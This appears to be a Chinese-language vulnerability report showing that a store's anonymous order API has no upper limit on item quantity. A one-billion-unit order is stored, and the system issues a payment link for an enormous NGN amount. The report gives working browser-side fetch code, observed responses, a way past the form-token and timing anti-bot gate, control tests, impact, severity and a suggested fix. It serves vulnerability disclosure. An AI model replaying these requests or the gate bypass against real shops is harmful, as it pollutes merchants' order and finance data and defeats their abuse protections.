# FirstFlip 商城建单接口 items[].quantity 无上界校验 → 订单金额与支付链接金额线性放大

## 0. 前置条件与前提

- 目标形态：商城子站（Next.js 风格 SPA，Cloudflare 前置）+ 自研 JSON API：
  - `GET  /api/store/form-token`（匿名可领，令牌形如 `<毫秒时间戳>.<44 位随机串>`，共 57 字符）
  - `POST /api/store/orders`（匿名建单）
  - `GET  /api/store/orders/{reference}`（回读）
  - `POST /api/store/orders/{reference}/pay-ngn`（签发法币支付链接）
  - 订单号形态 `STORE-<年>-<8 位 A-Z0-9>`
- 零账号、零 Cookie、零 Authorization。
- **两个必须满足的通道前提**：
  1. `form-token` 必须**浏览器同源上下文**领取。用 curl 即使补 `Origin` / `Referer` 也会被 `400 / 143B FORM_TOKEN` 门拦下 —— 这是本目标第一假阴性来源。
  2. 令牌领到后**必须等待 > 3 秒**再提交（实测 7.2–7.5s 最稳），否则同样 400。该 `ft` 是防秒提的时序门，不是一次性 nonce。
- 需要一个真实在售 `productId`（从 `GET /api/store/products?limit=100` 现取，勿抄历史值）。示例商品基准：`iPhone 16 Pro`，`priceUsd=802`，`variants: new=1042 / fairly_used=802 / second_hand+A=877`，`stock=null`（元数据层没有库存上限字段）。

## 1. 复现步骤（浏览器同源上下文执行）

```js
// browser.newContext({ignoreHTTPSErrors:true}) → goto https://app.<domain>/ → 页内 evaluate

// ① 同源领 form-token
const fr = await fetch('/api/store/form-token');
const tok = (await fr.json()).data.token;      // 57 字符：<ts>.<44位随机>

// ② 必须等待 >3s（实测 7200ms 稳定通过）
await sleep(7200);

// ③ 主判据：quantity = 1e9
await fetch('/api/store/orders', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({
    items: [{productId: '<在售PID>', quantity: 1000000000, condition: 'fairly_used', grade: null}],
    shippingAddress: {fullName: 'Test Buyer', email: '<自选邮箱>', phone: '+2348000000000',
                      address: '12 Test Street', city: 'Lagos', state: 'Lagos', country: 'Nigeria'},
    crypto: 'USDT', protection: false, paymentMethod: 'crypto', ft: tok
  })
});
```

实测回显（参考实例）：

```
POST /api/store/orders → HTTP 201, 511B
{"status":"success","data":{
  "orderId":"<24hex>","reference":"STORE-<年>-<8位>","cryptoCurrency":"USDT",
  "cryptoAmount":775768327903.3704,
  "ngnEquivalent":1090559600000000,
  "status":"pending_payment",
  "paymentAddress":"<TRC20 地址>","paymentNetwork":"<network>"}}
```

```js
// ④ 持久化回读：quantity 原样落库，未被钳制
await fetch('/api/store/orders/STORE-<年>-<8位>');
// → 200 {"items":[{"priceUsd":802,"quantity":1000000000,"condition":"fairly_used"}],
//        "subtotalUsd":802000000000,"totalUsd":802000000000,"wrapUsd":0}

// ⑤ 缺陷贯通到支付链路：系统据此签发巨额 NGN 托管支付链接
await fetch('/api/store/orders/STORE-<年>-<8位>/pay-ngn', {
  method: 'POST', headers: {'Content-Type': 'application/json'}, body: '{}'
});
// → 200 {"data":{"link":"https://checkout.flutterwave.com/v3/hosted/pay/flwlnk-...",
//        "amountNgn":1145087580000000,"usdTotal":802000000000,
//        "usdNgnRate":1359.8,"feePercent":5}}
```

数值校验：`802 × 1e9 = 8.02e11 USD`；`8.02e11 × 1359.8 × 1.05 = 1.14508758e15 NGN` —— 定价公式在 1e9 量级依然严格成立，说明**单价没有被篡改**，缺陷点是**数量上界/库存校验缺失**。

## 2. 判据（三档对照，缺一不可）

| 请求 | 期望 | 含义 |
|---|---|---|
| `quantity=1000000000` | **201**，`totalUsd=单价×1e9`，回读 quantity 仍 1e9 | **主判据命中**：无上界、无 clamp、无库存校验 |
| `quantity=1` | 201，`totalUsd=单价`；`pay-ngn` → `amountNgn = 单价×1359.8×1.05` | 计价公式正常，作为锚点 |
| `quantity=0 / -1 / 0.5` | **201 但落库被静默钳为 1**、`totalUsd=单价` | **阴性对照**：下界有校验（且是钳制而非报错），证明缺失的只是上界 |
| `POST .../pay-ngn` | 200 + `amountNgn` 与 `totalUsd×rate×1.05` 一致 | 缺陷从建单贯通到真实支付链接 |

`GET /api/store/products?limit=100` 里 `stock=null` —— 商品元数据层也没有「单次购买上限」字段可兜底。

## 3. 影响

- 单次匿名请求即可产出 **8020 亿美元 / 1.145 千万亿 NGN** 的「待支付」订单，并**持久化落库**（可反复 GET 回读）。
- 风险面：① 订单库/财务对账数据被污染、报表与 ERP 阈值被打爆；② 下游风控/清算按 quantity 批量计价时可能触发超卖、超发、超额结算；③ 以几乎零成本批量制造巨额待付单，形成对账噪音与客服/审核负担。
- **未实际支付**（仅到 `pending_payment` 与托管链接签发），无直接资金损失 ⇒ 定级 **medium**，不报 critical。

## 4. 失败 / 行为差异的常见原因

1. **用 curl 直接打建单**：即使补 `Origin`/`Referer` 仍被 `400 / 143B FORM_TOKEN` 拦 —— 必须浏览器同源上下文领 token 并提交。
2. **领 token 后立即提交**：时序门要求 > 3s（实测 7.2–7.5s 稳），否则 400。
3. **productId 是历史/下架值**：报错或落到别档价格。必须现取 catalog。
4. **只看到 quantity 非法被钳就收口**：`0 / -1 / 0.5` 都会被静默钳成 1（返回 201 而不是 400），这是「下界存在」的证据，恰恰反证「上界缺失」。
5. **误判为整数溢出**：1e9 远未触及边界，公式严格线性成立，修复应为业务上限（`le=<max>`、按 `maxQuantity`/库存夹取），不是换 64 位整型。
6. **响应被边缘层改写**：若返回 HTML 或统一 200 空壳，先打一条不存在路径对照，确认打到了真实 JSON 后端。

## 5. 边界（本次未覆盖，别过度声称）

- 未测 `stock` 非 null 商品的超卖语义；未测多商品混单；
- 未实际支付/转账（因此不主张直接资损）；
- 不主张单价可被压低：`grade` 会被丢弃、`condition` 缺失反而默认最贵档，`pay-ngn` 一律=`totalUsd×汇率×1.05`，套利方向不成立。